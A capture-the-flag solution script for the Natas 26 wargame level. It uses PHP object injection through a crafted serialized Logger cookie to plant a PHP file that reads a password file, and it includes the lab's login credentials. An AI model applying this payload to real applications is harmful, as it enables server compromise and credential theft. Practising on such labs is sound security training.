# https://pypi.org/project/phpserialize/

import requests
from base64 import b64decode, b64encode
from phpserialize import serialize, unserialize, phpobject

def b64e(s: str):
    return b64encode(bytes(s)).decode()

def fetch(path = '', **cookies):
    response = requests.get(
        f'http://natas26.natas.labs.overthewire.org/{path}',
        auth=('natas26', 'cVXXwxMS3Y26n5UZU89QgpGmWCelaQlE'),
        cookies=cookies,
    )
    return response


log_file = 'img/other.php'
phpsessid = 'fuck-you'
payload = '<?= file_get_contents("/etc/natas_webpass/natas27") ?>'

drawing = b64e(
    serialize(
        phpobject(
            'Logger',
            {
                'logFile': log_file,
                'initMsg': 'init msg',
                'exitMsg': payload,
            }
        ),
    ),
)

response = fetch(drawing=drawing, PHPSESSID=phpsessid)
print(response.content.decode())

response = fetch(path = log_file)
print(response.content)
